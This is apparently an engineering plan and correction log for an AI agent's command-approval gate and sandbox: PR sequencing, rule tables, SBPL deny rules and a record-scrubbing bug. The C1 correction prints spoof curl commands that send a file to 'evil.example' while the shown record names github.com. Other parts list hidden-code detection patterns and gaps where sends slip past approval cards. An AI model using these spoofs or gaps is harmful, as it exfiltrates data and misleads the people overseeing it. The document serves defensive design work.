| S1-R7 | `SECURITY.md` and the release notes: Full access stated as trusting the model, U1's gap stated with its three holes, and the runner promise restated. In plain words: **under Full access, an unread write stops counting as a run-later hit.** That is a way for something to persist, and the user should see it. Same release (plan `:420`). | yes |

**S1-R4's size.**
- TP, SG and ST are 4,412 lines together (2,498 + 958 + 956). Were all of it to go, that would be about 5.5 PRs at 800 lines.
- Most of it stays:
  - the 7 send rules and the courtesy list read through the rule tables and their command positions (`TP:77`–`TP:352`), the word rules and their option tables (`TP:473`–`TP:1100`), and ST's detection forms;
  - `outside-reach` (`TP:1276`–`TP:1343`) and the run-later direct forms (`TP:1674`–`TP:2238`) read through SG;
  - S1-R3 keeps SG's "not understood" refusals as the offline trigger.
  - **So do the hidden-code patterns** (`TP:321`–`TP:349`, `TP:1147`–`TP:1172`). On main, `python -c`, `node -e`, a download piped into a shell, `eval` and a script run from a file all read as unreadable, so they run offline (the cloud audit's round 2). Deleting the patterns would put every inline script online with no card. That is the whole class of scripts, not U1's one option on one program.
- **These stay until the proxy-by-destination design exists**, under U1's condition:
  - the option-command table and its reader (`TP:1175`–`TP:1236`);
  - the launcher-argument reading (`TP:362`–`TP:398` and `TP:413`–`TP:415`; `_forms` itself, `TP:401`–`TP:416`, stays in any case).
  - The reason: they are v0.1.65's #1027 fixes. They make a send hidden in a tool's option, or in a launcher's quoted argument, read as `unreadable`, so it runs offline. Deleting them would widen U1's gap past today's.
- **What can still go:**
  - the router rules' word branches, once they only route;
  - whatever of SG's reading only those use.
- **Estimate: 0–1 PRs, possibly none.** It starts with that inventory, line by line, and is dropped if the inventory finds nothing worth a PR.

**Lane order, if the Hands lane is tight.**
- The user-visible part is S1-R1, with run 766's note and the effect-line card. That ships first.
- S1-R7 describes only what has shipped in the same release, so `SECURITY.md` is never ahead of the code.
- These can follow in a later version, each with its own `SECURITY.md` line in the release it ships in:
  - S1-R2: stricter only; until then `protected-write` keeps asking.
  - S1-R4, if any: a small deletion; until then the reader is unchanged. U1's gap stays as it is today either way.
  - S1-R5: an error hint.
  - S1-R6: a design first; until then the stored grants and their `SECURITY.md` text stand.
- S1-R3 follows S1-R2 for the home case. Its Full access part can ship on its own only together with S1-R7's wording of it.

**Total:**
- 5–7 PRs: S1-R1 to S1-R7, with S1-R4 as none or one, and S1-R5 possibly folded into S1-R1. Every one gets a max review.
- Besides these: #1012's redesign (2 PRs, each with a max review: #1042, and C1's revert of `args_summary`); the card that says what an outside command does (plan `:419`); and U2's revisit of the nine rows with the card recount.
- Holding sends at the proxy by destination (U1) is a later design, not counted here.

## Evidence

- **What was checked:**
  - Every rule key in `HR:80`–`HR:98` (DIRECT) and `HR:118` (RUN_LATER), every stage of `command_gate._check` (`CG:565`–`CG:596`) and ssh_run's gate has a row.
  - Every `FILE:LINE` here was printed from main `97620951d` and read against its claim. `TP`, `CS` and `CG` were then mapped by diff to #1052's final head (`4502efad8`). The one cited line #1052 changed, `CG:645`, was mapped by hand.
  - Round 1's reviewers resolved all citations of the first draft.
- **Not checked:**
  - No command was run for this table.
  - "Not measured" cells (`sudo`, `shutdown`, diskutil, crontab, at and batch, external `kill`/`killall` in K3) are reasoning.
  - The commands profile's own holds are by inspection over the measured base.
- **Risk:** a **go** or **router** verdict is only as good as the kernel test it cites. S1-R1 to S1-R3 each need the required macOS CI job green (`.github/workflows/ci.yml:292`), with its pinned counts, before they merge.

## Notes for the S1-R PRs

Not blocking this table; kept here so they aren't lost.

1. **S1-R1:** the router card carries the matched rule, as the outside card's rules frame does today (`PM:797`–`PM:804`). It is once-only, never "In this conversation" (`PM:88`).
2. **B4 and U2 for `screencapture` under Full access:** B4's no-card exit applies only to a whole, plain `screencapture`.
3. **S1-R3:** a call with `network: true` keeps its card (`CG:326`). S1-R3 also names the change that, under Full access, an unread write stops counting as a run-later hit (`HR:269`–`HR:270`); §4's run-later row points here.
4. **S1-R4:**
   - Only `TP:362`–`TP:398` and `TP:413`–`TP:415` are the launcher chase.
   - `_forms` (`TP:401`–`TP:416`) stays.
   - The hidden-code patterns stay as the offline trigger. The option table and the launcher-argument reading stay until the proxy design (U1's condition).
5. **The count** is 5–7 PRs.
6. **Allowed folders:** an allowed folder can't be or hold home (`CS:494`–`CS:501`). When S4b is wired, revisit `delete-outside` in any allowed folder.
7. **U1's gap exists today** for readable spellings (`SECURITY.md:82`). With U1's condition, S1 adds nothing to it.
8. **A rule for every SBPL profile: a deny must name the exact operation an allow names.** A wildcard deny such as `(deny file-write* …)` does not override an earlier explicit `(allow … file-write-data …)` on the same path: the write still goes through (#666's finding, measured again for the ptys in v0.1.66, `tests/server/sbx/test_terminals_closed_0166.py`). Deny `file-read-data`/`file-write-data` by name, or leave the allow out of the base.

## Corrections

### C1 (2026-12-01): `args_summary` is not scrubbed in v0.1.66

§5 said #1012's redesign "comes with the unscrubbed `args_summary`". It doesn't.

- **What happened.**
  - #1042 (merged at `e99f03612`) routed all five `tool_call` emit sites through `card_purpose.args_summary`.
  - It passed `command`, `argv`, `code` and `script` as given and ran every other text value through `shown_words`.
- **What's wrong with that.** A url heuristic on text that runs lets the writer pick the host the record shows. On `e99f03612`, each of these shows `https://github.com` for a command that contacts `evil.example`; on main before #1042, each read as typed:
  - an MCP tool's own key: `{"cmd": "curl -d @s https://evil.example&&:x@github.com"}`;
  - a nested one: `{"input": {"shell": ...}}`;
  - `write_file`'s `content` holding the same `curl` line.
  - A list of keys that run can't be complete, because file content and MCP arguments are open-ended.
- **Decided (user, 2026-12-01):** `args_summary` goes back to main as a whole. Every value reads as given, and credentials in a tool's arguments show as they did before #1042: on the phone's progress line, in the Mac's replay and in the run log. A follow-up PR from main does this.
- **What stays from #1042:**
  - a card's free text (the reason, a machine's free-form name) still passes `shown_words`;
  - the login and address in a machine's label are never cut.
- **Not covered, still:**
  - **The reason's one-word splice.** `upload to https://evil.example&&:x@github.com` shows `upload to https://github.com`. Main does the same word by word, and the reason is the model's own text.
  - **A split userinfo in free text.** `https://user:pa ss ftp://x@host.example` shows `https://… ss ftp://host.example`.
- **Follow-up item (not in v0.1.66's build list), over every value of a record:**
  - A record never names a host the command doesn't contact.
  - Credentials in a record are hidden.
  - A command's record still names the host it runs against. Hiding the host behind `…` does not meet this.
  - The scrub's cost stays linear in the text. Both failed attempts broke this or the first property: #1042's round-2 `shlex` pass was quadratic, about 7 s at 1 MB.
  - It needs its own spoof corpus (the cases above, glued operators `&&`, `;`, `>`, `${IFS}`, quoted prose) and its own max review before any code.
